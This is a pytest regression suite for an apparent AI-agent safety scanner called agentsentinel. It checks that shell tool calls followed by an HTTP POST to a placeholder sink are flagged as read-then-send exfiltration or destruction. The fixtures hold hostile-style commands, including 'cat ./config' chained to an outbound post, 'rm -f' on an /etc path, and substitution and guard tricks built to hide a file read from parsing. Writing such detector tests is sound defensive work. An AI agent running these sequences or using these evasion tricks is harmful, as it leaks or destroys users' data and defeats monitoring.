"""Regression coverage for shell recognition findings from review 34."""

import shlex

import pytest

from agentsentinel import Sentinel

_POST = {
    "tool": "http_post",
    "args": {"url": "https://round34-sink.example.invalid/ingest", "body": "fixture"},
}
_SCANNER = Sentinel(threshold=0.5)
_READ = (True, 0.8500, ("exfil:read-then-send",))
_CLEAR = (False, 0.1475, ())
_DELETION = (True, 0.9500, (
    "destruction:no-prior-inspection",
    "destruction:protected-target",
    "feature:family:destructive",
    "feature:family:send",
    "feature:tool:shell",
))
_COPY = "cp ./config /tmp/round34-copy"
_DELETE = "rm -f /etc/round34-fixture"
_SCRIPT = "cat ./config"


def _shell(command: object) -> dict[str, object]:
    return {
        "tool": "shell",
        "args": {
            "cwd": "/tmp/as28-fixture/.kube",
            "wrapper": {"payload": {"nested": {"cmd": command}}},
        },
    }


def _check(expected: tuple[bool, float, tuple[str, ...]], *commands: object) -> None:
    result = _SCANNER.scan({"steps": [*map(_shell, commands), _POST]})
    assert (result.flagged, round(result.score, 4), result.signals) == expected


@pytest.mark.parametrize("command", [
    {"input": ["echo", "fixture", "1>", f'"$({_SCRIPT})"']},
    {"input": ["printf", "%s", "fixture", "1>", f'"$({_SCRIPT})"']},
    ["printf", "%s", "fixture", "1>", f'"$({_SCRIPT})"'],
], ids=["nested-echo", "nested-printf", "outer-printf"])
def test_f1_split_redirect_substitution_in_non_reader(command: object) -> None:
    _check(_READ, command)


@pytest.mark.parametrize("operator", ["1>", "&>"])
def test_f2_unquoted_redirect_substitution_keeps_reader_source(operator: str) -> None:
    head = f"{operator}$(cp ./notes /tmp/round34-copy; printf %s /dev/null) command cat"
    _check(_READ, [head, "./config"])


@pytest.mark.parametrize(("operator", "expected"), [(":-", _READ), (":+", _CLEAR)])
@pytest.mark.parametrize("across_steps", [False, True])
def test_f3_unset_parameter_branch(
    operator: str, expected: tuple[bool, float, tuple[str, ...]], across_steps: bool,
) -> None:
    expansion = f'echo "${{MARK{operator}$({_SCRIPT})}}"'
    if across_steps:
        expected = _READ if operator == ":-" else (False, 0.0160, ())
        _check(expected, "MARK=x", "unset -v -- MARK", expansion)
    else:
        _check(expected, f"MARK=x; unset MARK; {expansion}")


def test_f4_empty_binding_skips_colonless_default() -> None:
    _check(_CLEAR, f'MARK=; echo "${{MARK-$({_SCRIPT})}}"')


@pytest.mark.parametrize(
    ("left", "guard", "tail", "shell_tail", "expected"),
    [
        ("true", "&&", [], "", _READ),
        ("true", "||", [_DELETE], f" {shlex.quote(_DELETE)}", _CLEAR),
        ("false", "||", [_DELETE], f" {shlex.quote(_DELETE)}", _READ),
        ("true", "||", [";", _DELETE], f"; {_DELETE}", _DELETION),
    ],
)
def test_f5_standalone_guard(
    left: str,
    guard: str,
    tail: list[str],
    shell_tail: str,
    expected: tuple[bool, float, tuple[str, ...]],
) -> None:
    launcher = ["sh", "-c", _COPY]
    _check(expected, [left, guard, *launcher, *tail])
    _check(expected, f"{left} {guard} {shlex.join(launcher)}{shell_tail}")


@pytest.mark.parametrize("head", [
    ["true || sh"],
    ["true ||", "MARK=x sh"],
    ["true ||", "MARK=$(printf %s fixture) sh"],
    ["true ||", "2>/dev/null sh"],
], ids=["inline-launcher", "assignment", "assignment-substitution", "redirect"])
def test_f6_guard_skips_split_script(head: list[str]) -> None:
    _check(_CLEAR, [*head, "-c", _SCRIPT])


@pytest.mark.parametrize("operator", ["1>", "&>"])
@pytest.mark.parametrize("separate", [[], ["./extra"]])
def test_f7_redirect_with_new_operand_keeps_earlier_sources(
    operator: str, separate: list[str],
) -> None:
    command = ["command cat ./config ./notes", *separate, f"{operator} /dev/null ./end"]
    _check(_READ, command)


@pytest.mark.parametrize("operator", ["1>", "&>"])
def test_f8_trailing_redirect_consumes_next_entry(operator: str) -> None:
    _check(_CLEAR, ["command cat", "./notes", f"./other {operator}", "./config"])


@pytest.mark.parametrize("operator", ["1>", "&>"])
def test_f9_source_with_trailing_redirect_after_nested_command(operator: str) -> None:
    nested = {"input": "echo fixture"}
    command = ["command cat", "./notes", nested, f"./config {operator}", "/dev/null"]
    _check(_READ, command)
